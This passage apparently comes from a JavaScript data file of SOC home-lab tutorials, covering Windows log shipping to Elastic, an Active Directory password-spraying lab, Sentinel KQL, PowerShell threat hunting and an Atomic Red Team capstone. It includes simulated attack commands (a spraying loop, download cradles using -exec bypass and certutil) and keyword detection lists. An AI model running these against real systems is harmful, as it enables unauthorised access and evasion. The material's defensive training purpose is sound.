        desc: "PowerShell is faster than the GUI for log analysis. Learn these queries:",
        code: `# All failed logins in last 24 hours
Get-EventLog -LogName Security -InstanceId 4625 -Newest 50

# Process creation events with command lines
Get-WinEvent -FilterHashtable @{LogName='Security';Id=4688} | Select-Object -First 20 | Format-List

# Search for specific user in events
Get-WinEvent -FilterHashtable @{LogName='Security';Id=4624} | Where-Object {$_.Message -like '*hackersim*'}

# Export to CSV for analysis
Get-WinEvent -FilterHashtable @{LogName='Security';Id=4625} | Export-Csv -Path failed_logins.csv -NoTypeInformation`
      },
      {
        title: "Connect Windows logs to your Elastic SIEM",
        desc: "Install Winlogbeat to ship Windows events to the Elastic stack from Project 1.",
        code: `# Download Winlogbeat from elastic.co
# Extract and open winlogbeat.yml in Notepad:

winlogbeat.event_logs:
  - name: Security
    event_id: 4624, 4625, 4688, 4720, 4732
  - name: Microsoft-Windows-Sysmon/Operational

output.elasticsearch:
  hosts: ["YOUR-UBUNTU-VM-IP:9200"]

# Run in PowerShell as Admin:
.\\winlogbeat.exe setup
Start-Service winlogbeat`
      }
    ],
    challenges: [
      {
        problem: "4688 (process creation) events don't show command line arguments",
        fix: "Enable process command line logging: Group Policy Editor → Computer Configuration → Windows Settings → Security Settings → Advanced Audit Policy → Detailed Tracking → Enable 'Audit Process Creation'. Then also set the registry: HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System\\Audit → ProcessCreationIncludeCmdLine_Enabled = 1"
      },
      {
        problem: "Sysmon installation fails",
        fix: "Run PowerShell as Administrator (right-click → Run as Administrator). If the download fails, manually download Sysmon from live.sysinternals.com/Sysmon64.exe and the config from the SwiftOnSecurity GitHub page."
      },
      {
        problem: "Event Viewer is too slow with millions of events",
        fix: "Use PowerShell queries instead — they're much faster. Or filter by time first: Filter Current Log → Event sources, then narrow the time range. Consider clearing the log after each exercise (right-click Security → Clear Log) and start fresh."
      },
      {
        problem: "Winlogbeat can't connect to Elasticsearch",
        fix: "Confirm your Ubuntu VM's IP with: ip addr. Make sure Elastic is running: docker ps. Check firewall: sudo ufw allow 9200/tcp. Test connectivity from Windows: Test-NetConnection -ComputerName [IP] -Port 9200"
      }
    ],
    mediumTips: [
      "Make a reference table of Event IDs with plain-English meanings — readers will bookmark this",
      "Show an Event Viewer screenshot with annotations pointing to each field",
      "Connect each simulated attack to the MITRE ATT&CK technique it maps to",
      "Include the PowerShell queries as code blocks — readers can copy-paste them"
    ]
  },

  {
    id: 9, phase: 3, color: "red",
    title: "Windows SIEM integration",
    skills: "Monitoring & Alert Handling · Log Analysis",
    tools: "Winlogbeat · Elastic SIEM · Windows VM · KQL basics",
    tags: [{ label: "Winlogbeat", color: "blue" }, { label: "Elastic", color: "amber" }, { label: "Windows", color: "red" }],
    medium: '"Shipping Windows logs to a SIEM — a beginner\'s setup guide"',
    steps: [
      {
        title: "Prerequisites check",
        desc: "You need: Ubuntu VM with Elastic running (Project 1) and Windows VM with Sysmon installed (Project 8). Both VMs must be on the same VirtualBox network (set both to 'Internal Network' named 'soclab').",
        code: null
      },
      {
        title: "Download and install Winlogbeat on Windows",
        desc: "Winlogbeat is the official Elastic agent for Windows event logs. Download from elastic.co/downloads/beats/winlogbeat.",
        code: `# Extract the zip to C:\\winlogbeat\\
# Open PowerShell as Administrator, navigate there:
cd "C:\\winlogbeat"

# Install as Windows service
.\\install-service-winlogbeat.ps1`
      },
      {
        title: "Configure winlogbeat.yml",
        desc: "Edit C:\\winlogbeat\\winlogbeat.yml with Notepad. Configure which event logs to collect and where to send them.",
        code: `winlogbeat.event_logs:
  - name: Application
  - name: System
  - name: Security
    event_id: 4624, 4625, 4672, 4688, 4720, 4732, 4698
  - name: Microsoft-Windows-Sysmon/Operational
  - name: Windows PowerShell
    event_id: 400, 600
  - name: Microsoft-Windows-PowerShell/Operational
    event_id: 4103, 4104, 4105, 4106

output.elasticsearch:
  hosts: ["192.168.56.101:9200"]   # Your Ubuntu VM IP
  
setup.kibana:
  host: "192.168.56.101:5601"`
      },
      {
        title: "Set up and start Winlogbeat",
        desc: "Run setup to create the Kibana dashboards, then start the service.",
        code: `cd "C:\\winlogbeat"
.\\winlogbeat.exe setup -e
Start-Service winlogbeat

# Check it's running
Get-Service winlogbeat`
      },
      {
        title: "Verify data in Kibana",
        desc: "In your Ubuntu VM browser, open Kibana at localhost:5601. Go to Discover → select 'winlogbeat-*' index. You should see Windows events flowing in. Filter by event.code: 4625 to see failed logins.",
        code: null
      },
      {
        title: "Create Windows-specific detection rules",
        desc: "Build detection rules in Kibana Security → Rules for common Windows attacks.",
        code: `Rule 1: Multiple failed Windows logins
Index: winlogbeat-*
Query: event.code: 4625
Threshold: 5 times in 2 minutes
Severity: Medium

Rule 2: New local admin account created
Index: winlogbeat-*
Query: event.code: 4720 AND winlog.event_data.PrivilegeList: *SeDebugPrivilege*
Severity: High

Rule 3: Suspicious PowerShell encoded command
Index: winlogbeat-*
Query: event.code: 4104 AND winlog.event_data.ScriptBlockText: *EncodedCommand*
Severity: High

Rule 4: Scheduled task creation (persistence)
Index: winlogbeat-*
Query: event.code: 4698
Severity: Medium`
      },
      {
        title: "Build a Windows security dashboard",
        desc: "In Kibana → Dashboard → Create. Add visualizations for: failed login heatmap by hour, top accounts being targeted, process creation timeline, Sysmon network connections.",
        code: null
      }
    ],
    challenges: [
      {
        problem: "Winlogbeat service starts but no data appears in Kibana",
        fix: "Check Winlogbeat logs: Get-Content 'C:\\ProgramData\\winlogbeat\\Logs\\winlogbeat' -Wait. Look for 'connection refused' or 'timeout'. Verify the Ubuntu VM IP is correct and Elasticsearch is running. Try pinging from Windows: ping [Ubuntu VM IP]"
      },
      {
        problem: "The winlogbeat-* index pattern doesn't appear in Kibana",
        fix: "In Kibana → Stack Management → Index Patterns → Create. Type 'winlogbeat-*' and click Create. If it says 'no indices match', wait a few minutes for data to arrive — Winlogbeat sends in batches."
      },
      {
        problem: "Sysmon events not showing up even though it's installed",
        fix: "Verify Sysmon is running: Get-Service Sysmon64. Check the log path in winlogbeat.yml exactly matches: Microsoft-Windows-Sysmon/Operational (case sensitive). Restart Winlogbeat after any config change."
      }
    ],
    mediumTips: [
      "Show the before/after — Event Viewer GUI vs the Kibana dashboard doing the same job",
      "Explain why a SIEM is better than checking Windows logs manually",
      "Include screenshots of your detection rules firing with the alert details",
      "Show the Winlogbeat config file with comments explaining each line"
    ]
  },

  {
    id: 10, phase: 3, color: "red",
    title: "Active Directory attack & detection lab",
    skills: "Incident Triage · Monitoring & Alert Handling",
    tools: "Windows Server VM · Windows 10 VM · Event Viewer · BloodHound",
    tags: [{ label: "Active Directory", color: "red" }, { label: "Windows Server", color: "blue" }, { label: "Advanced", color: "red" }],
    medium: '"Detecting Active Directory attacks in a home lab"',
    steps: [
      {
        title: "Download Windows Server evaluation",
        desc: "Go to microsoft.com/en-us/evalcenter/evaluate-windows-server-2022. Download the ISO (180-day free trial). Create a new VM: 4GB RAM, 60GB storage, 2 CPUs. Install Windows Server 2022.",
        code: null
      },
      {
        title: "Promote the server to a Domain Controller",
        desc: "Install Active Directory Domain Services and create your lab domain.",
        code: `# In PowerShell as Administrator on Windows Server:
Install-WindowsFeature AD-Domain-Services -IncludeManagementTools

# Promote to Domain Controller
Install-ADDSForest -DomainName "soclab.local" -DomainNetbiosName "SOCLAB" -InstallDns -Force

# Server will reboot automatically`
      },
      {
        title: "Join your Windows 10 VM to the domain",
        desc: "Both VMs must be on the same Internal Network in VirtualBox. Then join the workstation to the domain.",
        code: `# On Windows 10 VM — set DNS to point to Server IP:
# Control Panel → Network → Adapter Settings → IPv4 → DNS: [Server IP]

# Join domain:
# Settings → About → Join a domain → soclab.local
# Enter domain admin credentials
# Reboot`
      },
      {
        title: "Create test users and groups in AD",
        desc: "Create realistic users so you have a proper AD environment to attack.",
        code: `# On the Domain Controller, in PowerShell:
# Create users
New-ADUser -Name "John Smith" -SamAccountName "jsmith" -AccountPassword (ConvertTo-SecureString "Password123!" -AsPlainText -Force) -Enabled $true
New-ADUser -Name "Alice Admin" -SamAccountName "aadmin" -AccountPassword (ConvertTo-SecureString "Password123!" -AsPlainText -Force) -Enabled $true

# Create group and add user
New-ADGroup -Name "Finance" -GroupScope Global
Add-ADGroupMember -Identity "Finance" -Members "jsmith"

# Add aadmin to Domain Admins
Add-ADGroupMember -Identity "Domain Admins" -Members "aadmin"`
      },
      {
        title: "Simulate password spraying attack",
        desc: "Password spraying = trying ONE common password against MANY accounts. Generates Event 4771 and 4625.",
        code: `# On Windows 10 VM — simulate spraying:
$users = @("jsmith","aadmin","administrator","guest")
$password = "Summer2024!"

foreach ($user in $users) {
  try {
    $secpass = ConvertTo-SecureString $password -AsPlainText -Force
    $creds = New-Object System.Management.Automation.PSCredential("SOCLAB\\$user", $secpass)
    Get-ADUser -Filter * -Credential $creds
  } catch { Write-Host "Failed: $user" }
}`
      },
      {
        title: "Detect the attack in Event Viewer / SIEM",
        desc: "On the Domain Controller, open Event Viewer → Windows Logs → Security. Filter for Event ID 4771 (Kerberos pre-auth failed). You'll see all the failed attempts with the usernames targeted.",
        code: `# Or use PowerShell on DC:
Get-WinEvent -FilterHashtable @{LogName='Security';Id=4771} -MaxEvents 50 |
  Select-Object TimeCreated,
    @{N='Username';E={$_.Properties[0].Value}},
    @{N='ClientIP';E={$_.Properties[6].Value}}`
      },
      {
        title: "Simulate and detect privilege escalation",
        desc: "Add a regular user to Domain Admins (mimics what attackers do after initial access). Detect via Event 4732.",
        code: `# As attacker on DC (simulate):
Add-ADGroupMember -Identity "Domain Admins" -Members "jsmith"

# On DC — detect with Event 4732:
Get-WinEvent -FilterHashtable @{LogName='Security';Id=4732} -MaxEvents 10 |
  Format-List TimeCreated, Message`
      }
    ],
    challenges: [
      {
        problem: "Domain join fails with 'server not found'",
        fix: "The DNS on the Windows 10 VM must point to the Domain Controller's IP. Go to Network Adapter settings → IPv4 → set Preferred DNS to the DC's IP. Also make sure both VMs are on the same VirtualBox Internal Network."
      },
      {
        problem: "PowerShell commands fail with 'Active Directory module not found'",
        fix: "Install RSAT tools: Add-WindowsCapability -Online -Name Rsat.ActiveDirectory.DS-LDS.Tools~~~~0.0.1.0. Or run commands directly on the Domain Controller where AD tools are already installed."
      },
      {
        problem: "Not seeing 4771 events — only 4625",
        fix: "4771 is Kerberos-specific and only appears when authenticating to the domain. If you're seeing 4625, you're testing local accounts. Make sure you're using SOCLAB\\username format and the DC is the target."
      }
    ],
    mediumTips: [
      "Include a network diagram showing DC ↔ workstation topology",
      "Map each simulated attack to its MITRE ATT&CK technique ID (e.g. T1110.003 for password spraying)",
      "Show the full Event ID details pane with annotations",
      "Discuss what defenders should do when they see these events — the response playbook"
    ]
  },

  {
    id: 11, phase: 3, color: "red",
    title: "Microsoft Defender & Sentinel familiarization",
    skills: "Monitoring & Alert Handling · Basic Threat Analysis",
    tools: "Microsoft Defender Evaluation Lab · Microsoft Sentinel · KQL",
    tags: [{ label: "Sentinel", color: "blue" }, { label: "KQL", color: "amber" }, { label: "Defender", color: "red" }],
    medium: '"Getting started with Microsoft Sentinel as a SOC beginner"',
    steps: [
      {
        title: "Set up a free Azure account",
        desc: "Go to azure.microsoft.com/free. Sign up with a Microsoft account. You get $200 credit for 30 days — more than enough for this project. No charges if you stay within free tier limits.",
        code: null
      },
      {
        title: "Enable Microsoft Sentinel",
        desc: "In the Azure portal (portal.azure.com): Create a resource → Microsoft Sentinel → Create. Create a new Log Analytics Workspace (this is where logs are stored). Attach Sentinel to it.",
        code: null
      },
      {
        title: "Connect a Windows data source",
        desc: "In Sentinel → Data Connectors → search 'Windows Security Events'. Click Open Connector Page → Install the agent on your Windows VM. This connects your lab to Sentinel.",
        code: `# On your Windows VM, download the MMA agent
# from the link Sentinel provides.
# Install with Workspace ID and Primary Key from
# Sentinel → Settings → Workspace Settings → Agents`
      },
      {
        title: "Trigger test alerts with EICAR",
        desc: "EICAR is a standard harmless test file that antivirus treats as malware — safe and legal to use.",
        code: `# Download the EICAR test string (harmless):
# Visit: eicar.org/download-anti-malware-testfile/
# Download eicar.com — Defender will immediately flag it

# Or create it in PowerShell:
$eicar = 'X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*'
$eicar | Out-File -FilePath "$env:TEMP\\eicar_test.txt"`
      },
      {
        title: "Explore Sentinel Incidents",
        desc: "In Sentinel → Incidents, you'll see alerts generated from your Windows VM. Click an incident to investigate: see the entities involved, the timeline, and related alerts.",
        code: null
      },
      {
        title: "Write your first KQL query",
        desc: "KQL (Kusto Query Language) is the query language for Sentinel and Defender. In Sentinel → Logs, write these queries:",
        code: `// All failed logins in last 24 hours
SecurityEvent
| where EventID == 4625
| where TimeGenerated > ago(24h)
| project TimeGenerated, Account, IpAddress, LogonTypeName
| order by TimeGenerated desc

// Top accounts with failed logins
SecurityEvent
| where EventID == 4625
| summarize FailedAttempts = count() by Account
| order by FailedAttempts desc
| take 10

// New user accounts created
SecurityEvent
| where EventID == 4720
| project TimeGenerated, Account, SubjectUserName
| order by TimeGenerated desc

// Suspicious PowerShell execution
SecurityEvent
| where EventID == 4688
| where Process has "powershell"
| where CommandLine has_any ("EncodedCommand", "IEX", "DownloadString", "bypass")
| project TimeGenerated, Computer, Account, CommandLine`
      },
      {
        title: "Create a Sentinel analytic rule",
        desc: "Sentinel → Analytics → Create → Scheduled query rule. Use one of your KQL queries to build an alert that fires automatically.",
        code: `Rule name: Multiple Failed Logons
Tactics: Credential Access
Severity: Medium
Query (KQL):
SecurityEvent
| where EventID == 4625
| where TimeGenerated > ago(5m)
| summarize Count = count() by Account, IpAddress
| where Count > 5

Alert threshold: when results > 0
Query frequency: Every 5 minutes
Lookup period: Last 5 minutes`
      }
    ],
    challenges: [
      {
        problem: "Azure account asks for credit card",
        fix: "The free account requires a card but won't charge unless you upgrade. If you don't want to add a card, use the Microsoft Defender Evaluation Lab at security.microsoft.com/evaluationlab — it's completely free and already provisioned with Windows VMs and pre-triggered alerts. No Azure account needed."
      },
      {
        problem: "Data connector shows 'not connected'",
        fix: "After installing the MMA agent on your Windows VM, it can take up to 15 minutes for data to appear. Check the agent status: Control Panel → Microsoft Monitoring Agent → Azure Log Analytics → check the Status tab."
      },
      {
        problem: "KQL queries return no results",
        fix: "Check the time range — default is last 24 hours. If you just connected the data source, try 'Last 30 minutes'. Also verify the table name — type 'SecurityEvent |' and press Shift+Space to see available tables and columns."
      }
    ],
    mediumTips: [
      "Screenshot the Sentinel incident investigation page — it's impressive and shows real SOC tooling",
      "Explain KQL like you're teaching a beginner — compare it to SQL they might already know",
      "Show a before/after: raw log → KQL query → clean alert",
      "Note which Sentinel features are free vs paid — readers need to know the cost implications"
    ]
  },

  {
    id: 12, phase: 3, color: "red",
    title: "PowerShell log analysis & threat hunting",
    skills: "Log Analysis · Basic Threat Analysis",
    tools: "Windows VM · PowerShell · Event Viewer · Sysmon",
    tags: [{ label: "PowerShell", color: "red" }, { label: "Threat Hunting", color: "amber" }, { label: "Windows", color: "blue" }],
    medium: '"Why SOC analysts need to understand PowerShell logging"',
    steps: [
      {
        title: "Enable PowerShell logging (the setup most orgs miss)",
        desc: "By default, Windows logs almost nothing about PowerShell execution. Enable all three logging types.",
        code: `# Open Group Policy Editor: Win+R → gpedit.msc
# Navigate to:
# Computer Configuration → Administrative Templates
# → Windows Components → Windows PowerShell

# Enable these three settings:
# ✓ Turn on Module Logging → Enabled → Module Names: *
# ✓ Turn on Script Block Logging → Enabled
# ✓ Turn on PowerShell Transcription → Enabled
#   → Set transcript output directory: C:\\PSLogs\\

# Apply: gpupdate /force`
      },
      {
        title: "Understand the PowerShell event IDs",
        desc: "These are the events that capture attacker PowerShell activity:",
        code: `Event Log: Windows PowerShell
400  — Engine started (PowerShell session began)
600  — Provider loaded

Event Log: Microsoft-Windows-PowerShell/Operational
4103 — Module logging (commands run, with output)
4104 — Script block logging (FULL script content captured — most important)
4105 — Command started
4106 — Command completed

Why 4104 matters:
Even obfuscated/encoded PowerShell gets DECODED and logged here.
An attacker runs: powershell -EncodedCommand <base64>
Event 4104 logs the DECODED version — the actual malicious code.`
      },
      {
        title: "Simulate malicious PowerShell patterns",
        desc: "Generate the events that you'd see from a real attacker. These are all benign simulations — no actual malware.",
        code: `# Download cradle (common malware delivery method)
powershell -exec bypass -c "Invoke-WebRequest -Uri 'http://example.com/test.txt' -OutFile '$env:TEMP\\test.txt'"

# Base64 encoded command (obfuscation)
$cmd = "Write-Host 'This is obfuscated'"
$encoded = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($cmd))
powershell -EncodedCommand $encoded

# Suspicious LOLBIN usage (living off the land)
powershell -c "certutil -urlcache -f http://example.com/test.txt $env:TEMP\\test2.txt"

# WMI execution (lateral movement technique)
powershell -c "Invoke-WmiMethod -Class Win32_Process -Name Create -ArgumentList 'notepad.exe'"

# Credential dumping attempt (fails safely without admin but generates logs)
powershell -c "Get-Credential" 2>$null`
      },
      {
        title: "Hunt the logs manually",
        desc: "Open Event Viewer → Applications and Services Logs → Microsoft → Windows → PowerShell → Operational. Filter by Event ID 4104 and read the script block content.",
        code: null
      },
      {
        title: "Hunt with PowerShell queries",
        desc: "Query PowerShell logs programmatically — much faster than the GUI.",
        code: `# Find all script block events from last hour
Get-WinEvent -FilterHashtable @{
  LogName = 'Microsoft-Windows-PowerShell/Operational'
  Id = 4104
  StartTime = (Get-Date).AddHours(-1)
} | Select-Object TimeCreated,
  @{N='ScriptBlock';E={$_.Properties[2].Value}} |
  Format-List

# Hunt for common malicious keywords
$keywords = @('EncodedCommand','DownloadString','IEX','Invoke-Expression',
               'WebClient','bypass','mimikatz','Invoke-Mimikatz','AMSI')

Get-WinEvent -FilterHashtable @{LogName='Microsoft-Windows-PowerShell/Operational';Id=4104} |
  ForEach-Object {
    $msg = $_.Message
    foreach ($kw in $keywords) {
      if ($msg -match $kw) {
        [PSCustomObject]@{
          Time = $_.TimeCreated
          Keyword = $kw
          Snippet = ($msg -split "Script Block Text")[1]
        }
        break
      }
    }
  }`
      },
      {
        title: "Review transcript files",
        desc: "If you enabled transcription, browse to C:\\PSLogs\\ — you'll find text files with the complete session history of every PowerShell window.",
        code: `# List transcript files
Get-ChildItem C:\\PSLogs -Recurse

# Read the most recent
Get-Content (Get-ChildItem C:\\PSLogs -Recurse | Sort-Object LastWriteTime | Select-Object -Last 1).FullName`
      },
      {
        title: "Write a PowerShell threat hunting script",
        desc: "Create a reusable script that hunts for suspicious PowerShell across your environment.",
        code: `#!/usr/bin/env powershell
# ps_threat_hunt.ps1

param(
  [int]$HoursBack = 24,
  [switch]$ExportCSV
)

$keywords = @('EncodedCommand','-enc','-e ','DownloadString',
              'IEX','Invoke-Expression','WebClient','bypass',
              'hidden','noprofile','NonInteractive')

$results = Get-WinEvent -FilterHashtable @{
  LogName = 'Microsoft-Windows-PowerShell/Operational'
  Id = 4104
  StartTime = (Get-Date).AddHours(-$HoursBack)
} -ErrorAction SilentlyContinue |
  ForEach-Object {
    $msg = $_.Message
    $matched = $keywords | Where-Object { $msg -match $_ }
    if ($matched) {
      [PSCustomObject]@{
        Time        = $_.TimeCreated
        EventId     = $_.Id
        Keywords    = ($matched -join ', ')
        ScriptSnip  = ($msg -split "Script Block Text")[1].Substring(0,[Math]::Min(300,($msg -split "Script Block Text")[1].Length))
      }
    }
  }

Write-Host "=== PowerShell Threat Hunt Results ===" -ForegroundColor Cyan
Write-Host "Timeframe: Last $HoursBack hours" -ForegroundColor Gray
Write-Host "Suspicious events found: $($results.Count)" -ForegroundColor Yellow
$results | Format-Table -AutoSize

if ($ExportCSV) {
  $results | Export-Csv -Path "ps_hunt_$(Get-Date -Format yyyyMMdd).csv" -NoTypeInformation
  Write-Host "Exported to CSV" -ForegroundColor Green
}`
      }
    ],
    challenges: [
      {
        problem: "Group Policy changes aren't taking effect",
        fix: "Run: gpupdate /force in an elevated PowerShell, then close and reopen PowerShell. If using a standalone machine (not domain-joined), the Group Policy Editor may not save correctly — use the registry instead: Set-ItemProperty -Path 'HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows\\PowerShell\\ScriptBlockLogging' -Name 'EnableScriptBlockLogging' -Value 1 -Type DWord"
      },
      {
        problem: "Event 4104 shows 'This script contains malicious content' warning",
        fix: "This is normal and expected — it means AMSI (the Windows antimalware scanner) flagged the script block. The event is still logged fully and this flag is actually USEFUL to hunt on."
      },
      {
        problem: "Too many 4104 events from legitimate activity",
        fix: "Filter by focusing on the suspicious keywords script above. Legitimate PowerShell rarely uses EncodedCommand or Invoke-Expression. Also whitelist known-good scripts by their file path."
      }
    ],
    mediumTips: [
      "Show the same encoded command before and after decoding — the 'aha moment' for readers",
      "Explain AMSI and why attackers try to bypass it",
      "Include your full hunting script in a GitHub Gist",
      "Show a real de-obfuscated malicious PowerShell snippet from a sandbox like Any.Run (already public)"
    ]
  },

  {
    id: 13, phase: 3, color: "red",
    title: "Full Windows incident response simulation",
    skills: "All skills combined — capstone project",
    tools: "Atomic Red Team · Sysmon · Elastic SIEM · Winlogbeat",
    tags: [{ label: "Capstone", color: "red" }, { label: "ATT&CK", color: "amber" }, { label: "Advanced", color: "red" }],
    medium: '"Simulating and responding to a Windows attack — full walkthrough"',
    steps: [
      {
        title: "Prerequisites: your full lab must be running",
        desc: "You need all three previous Windows components: Ubuntu VM with Elastic + Kibana running (Project 1 & 9), Windows VM with Sysmon and Winlogbeat shipping logs to Elastic, Active Directory lab (optional but recommended from Project 10).",
        code: null
      },
      {
        title: "Install Atomic Red Team",
        desc: "Atomic Red Team is a library of small, self-contained tests mapped to MITRE ATT&CK. It lets you safely simulate real attacks.",
        code: `# On Windows VM — PowerShell as Administrator
# First, allow script execution:
Set-ExecutionPolicy Bypass -Scope CurrentUser

# Install the Invoke-AtomicRedTeam module
IEX (IWR 'https://raw.githubusercontent.com/redcanaryco/invoke-atomicredteam/master/install-atomicredteam.ps1' -UseBasicParsing)
Install-AtomicRedTeam -getAtomics -Force`
      },
      {
        title: "Pick your attack scenario",
        desc: "Choose a realistic attack chain that a Tier-1 SOC analyst would encounter. We'll simulate a phishing → execution → persistence → discovery chain.",
        code: `# Our scenario attack chain:
T1566.001  → Spearphishing attachment (simulated)
T1059.001  → PowerShell execution
T1053.005  → Scheduled task persistence
T1082      → System information discovery
T1087.001  → Local account enumeration
T1021.001  → Remote desktop protocol lateral movement (simulated)
T1041      → Exfiltration over C2 channel (simulated)`
      },
      {
        title: "Execute the attack techniques",
        desc: "Run each Atomic Red Team test. Each one generates specific log events you must detect.",
        code: `# PowerShell execution (T1059.001)
Invoke-AtomicTest T1059.001 -TestNumbers 1

# Scheduled task persistence (T1053.005)
Invoke-AtomicTest T1053.005 -TestNumbers 1,2

# System discovery (T1082)
Invoke-AtomicTest T1082 -TestNumbers 1

# Account enumeration (T1087.001)
Invoke-AtomicTest T1087.001 -TestNumbers 1

# Wait after each — give Winlogbeat time to ship logs
# Then switch to Kibana and hunt for each event`
      },
      {
        title: "Detect each technique in your SIEM",
        desc: "For each Atomic test you ran, go to Kibana and find the evidence. Document the exact Kibana query and screenshot the results.",
        code: `# Kibana KQL queries for each technique:

# T1059.001 — PowerShell execution
event.code: 4104 AND winlog.event_data.ScriptBlockText: *

# T1053.005 — Scheduled task
event.code: 4698

# T1082 — System info discovery
event.code: 4688 AND process.command_line: *systeminfo*

# T1087.001 — Account enumeration
event.code: 4688 AND process.command_line: (*net user* OR *net localgroup*)`
      },
      {
        title: "Build the incident timeline",
        desc: "Reconstruct the full attack from beginning to end using the log evidence. This is the core analyst deliverable.",
        code: `ATTACK TIMELINE
===============
[Time] T1059.001 — PowerShell process spawned
       Event 4688: powershell.exe -EncodedCommand [...]
       Parent: explorer.exe (user-initiated)

[Time] T1053.005 — Scheduled task created
       Event 4698: Task name: 'WindowsUpdateHelper'
       Command: powershell.exe -exec bypass [...]

[Time] T1082 — System discovery
       Event 4688: systeminfo.exe, whoami.exe, ipconfig.exe
       (classic post-exploitation enumeration pattern)

[Time] T1087.001 — Account enumeration
       Event 4688: net.exe user, net.exe localgroup administrators`
      },
      {
        title: "Write the full incident report",
        desc: "This is your capstone artifact — the professional-grade document that combines everything you've learned.",
        code: `SECURITY INCIDENT REPORT
========================
Date: [Date]
Analyst: [Name]
Severity: P2 — High
Status: Detected, Simulated Environment

EXECUTIVE SUMMARY
A multi-stage attack simulation was executed on [hostname] covering
initial execution through system discovery. All techniques were detected
via SIEM correlation rules and Sysmon telemetry.

ATTACK CHAIN (MITRE ATT&CK)
T1059.001 PowerShell → T1053.005 Scheduled Task →
T1082 System Discovery → T1087.001 Account Enumeration

DETECTION COVERAGE
Technique    | Detected | Event ID | Detection Time
T1059.001    |   YES    | 4104     | [time]
T1053.005    |   YES    | 4698     | [time]
T1082        |   YES    | 4688     | [time]
T1087.001    |   YES    | 4688     | [time]

INDICATORS OF COMPROMISE
Files:   [paths of files created by Atomic tests]
Tasks:   [scheduled task names created]
Cmds:    [PowerShell command lines executed]

CONTAINMENT RECOMMENDATIONS
1. Isolate affected host from network
2. Remove persistence mechanism (scheduled task)
3. Reset credentials for affected accounts
4. Enable enhanced PowerShell logging org-wide
5. Add detection rules for encoded PowerShell

GAPS IDENTIFIED
- Alert fatigue: too many 4688 events, need better baselining
- Missing: no email gateway logging to detect initial phishing
- Missing: no EDR for memory-based attacks`
      },
      {
        title: "Clean up Atomic Red Team artifacts",
        desc: "Always clean up after testing — Atomic Red Team provides cleanup commands.",
        code: `# Cleanup all tests you ran
Invoke-AtomicTest T1059.001 -TestNumbers 1 -Cleanup
Invoke-AtomicTest T1053.005 -TestNumbers 1,2 -Cleanup
Invoke-AtomicTest T1082 -TestNumbers 1 -Cleanup
Invoke-AtomicTest T1087.001 -TestNumbers 1 -Cleanup`
      }
    ],
    challenges: [
      {
        problem: "Atomic Red Team installation fails with download errors",
        fix: "If GitHub is blocked, download the repo as a ZIP: github.com/redcanaryco/atomic-red-team → Code → Download ZIP. Extract to C:\\AtomicRedTeam\\atomics. Then: Import-Module 'C:\\AtomicRedTeam\\invoke-atomicredteam\\Invoke-AtomicRedTeam.psd1'"
      },
      {
        problem: "Antivirus blocks Atomic Red Team tests",
        fix: "This is actually realistic — in real orgs the AV would catch some attacks. Add the AtomicRedTeam folder to Windows Defender exclusions: Add-MpPreference -ExclusionPath 'C:\\AtomicRedTeam'. For SOC learning this is acceptable — document in your report that AV was excluded for testing."
      },
      {
        problem: "Can't correlate the Atomic test with the SIEM event",
        fix: "Note the exact time you ran each test. In Kibana, use a narrow time range around that time. Atomic Red Team's verbose output shows exactly what process names and file paths it uses — search for those specifically."
      },
      {
        problem: "Incident report feels repetitive or too technical",
        fix: "Write the Executive Summary last and in plain English — pretend you're explaining to a manager with no security background. The technical details go in the body. A good report has: one sentence summary, business impact, what was detected, what was done."
      }
    ],
    mediumTips: [
      "Frame the article as a story: 'I played both attacker and defender in the same lab'",
      "Include your MITRE ATT&CK Navigator screenshot with the simulated techniques highlighted",
      "Show the Kibana timeline view spanning the full attack duration",
      "Include your full incident report — it's the most impressive artifact in this project",
      "End with: what detection gaps did you find? This shows security maturity"
    ]
  }
];
